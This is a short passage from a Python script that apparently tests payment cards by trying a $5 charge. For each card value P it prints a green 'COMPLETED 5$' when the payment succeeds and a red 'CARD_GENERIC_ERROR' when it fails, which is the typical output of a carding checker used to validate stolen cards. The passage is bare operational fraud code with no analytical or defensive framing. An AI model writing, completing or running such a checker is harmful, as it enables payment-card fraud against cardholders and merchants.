	    cookies=s.cookies,
	    headers=headers,
	    json=json_data,
	)
	if  'Payment captured successfully' in response.text:
		print(G+f'{P} >> COMPLETED 5$')
	elif 'COMPLETED' in response.text:
		print(G+f'{P} >> COMPLETED 5$')
	elif 'CARD_GENERIC_ERROR' in response.text:
		print(R+f'{P} >> CARD_GENERİC_ERROR')
	else:
		print(response.text)